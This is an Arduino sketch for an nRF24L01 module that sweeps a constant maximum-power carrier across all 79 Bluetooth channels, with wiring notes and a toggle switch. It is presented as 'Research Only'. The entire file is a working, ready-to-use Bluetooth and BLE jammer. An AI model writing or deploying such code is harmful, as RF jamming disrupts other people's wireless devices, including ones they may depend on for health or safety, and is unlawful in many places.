/*
 * Arduino Uno + nRF24L01 - Full‑band Bluetooth Jamming (Research Only)
 * 
 * Toggle switch control:
 *   ON  -> constant carrier sweeps through all 79 Bluetooth channels
 *   OFF -> carrier stopped
 * 
 * Sweeps channels 0–78 (2400–2478 MHz) which covers the entire Bluetooth Classic band.
 * For BLE, this also covers its 40 channels as they fall within this range.
 * 
 * Library: TMRh20/RF24 (https://github.com/tmrh20/RF24/)
 * 
 * Wiring:
 *   nRF24L01: VCC→3.3V, GND→GND, CE→9, CSN→10, SCK→13, MOSI→11, MISO→12
 *   Toggle switch: one terminal → pin 2, other terminal → GND
 *   Built-in LED: pin 13
 */

#include "RF24.h"

RF24 radio(9, 10);                // CE, CSN

const int switchPin = 2;          // Toggle switch (active LOW)
const int ledPin = 13;            // Built-in LED

// Bluetooth channel range (0–78 = 79 channels, covering 2400–2478 MHz)
const int firstChannel = 0;
const int lastChannel = 78;
const int totalChannels = lastChannel - firstChannel + 1;

int currentChannel = firstChannel;    // Current channel being jammed

bool jammingActive = false;

unsigned long lastChannelChange = 0;
const unsigned long channelHoldTime = 10;   // ms per channel (adjust as needed)

void setup() {
  Serial.begin(115200);
  pinMode(switchPin, INPUT_PULLUP);
  pinMode(ledPin, OUTPUT);
  digitalWrite(ledPin, LOW);

  if (radio.begin()) {
    delay(200);
    Serial.println("Radio Initialized!");

    // Configure for constant carrier
    radio.setAutoAck(false);
    radio.stopListening();
    radio.setRetries(0, 0);
    radio.setPayloadSize(5);
    radio.setAddressWidth(3);
    radio.setPALevel(RF24_PA_MAX, true);
    radio.setDataRate(RF24_2MBPS);
    radio.setCRCLength(RF24_CRC_DISABLED);

    radio.printPrettyDetails();
    Serial.println("Ready. Toggle switch to start jamming.");
  } else {
    Serial.println("Failed to initialize radio!");
    while (1);
  }
}

void loop() {
  bool switchState = (digitalRead(switchPin) == LOW);

  // Handle switch change
  if (switchState != jammingActive) {
    jammingActive = switchState;
    if (jammingActive) {
      Serial.println("Jamming ON - starting channel sweep");
      digitalWrite(ledPin, HIGH);
      startCarrierOnChannel(currentChannel);
      lastChannelChange = millis();
    } else {
      Serial.println("Jamming OFF");
      digitalWrite(ledPin, LOW);
      radio.stopConstCarrier();
    }
  }

  // If jamming active, cycle through all channels
  if (jammingActive) {
    unsigned long now = millis();
    if (now - lastChannelChange >= channelHoldTime) {
      // Move to next channel, wrap around
      currentChannel++;
      if (currentChannel > lastChannel) {
        currentChannel = firstChannel;
      }
      startCarrierOnChannel(currentChannel);
      lastChannelChange = now;
    }
  }
}

void startCarrierOnChannel(byte channel) {
  radio.stopConstCarrier();
  radio.setChannel(channel);
  radio.startConstCarrier(RF24_PA_MAX, channel);
  Serial.print("Carrier on channel ");
  Serial.println(channel);
}
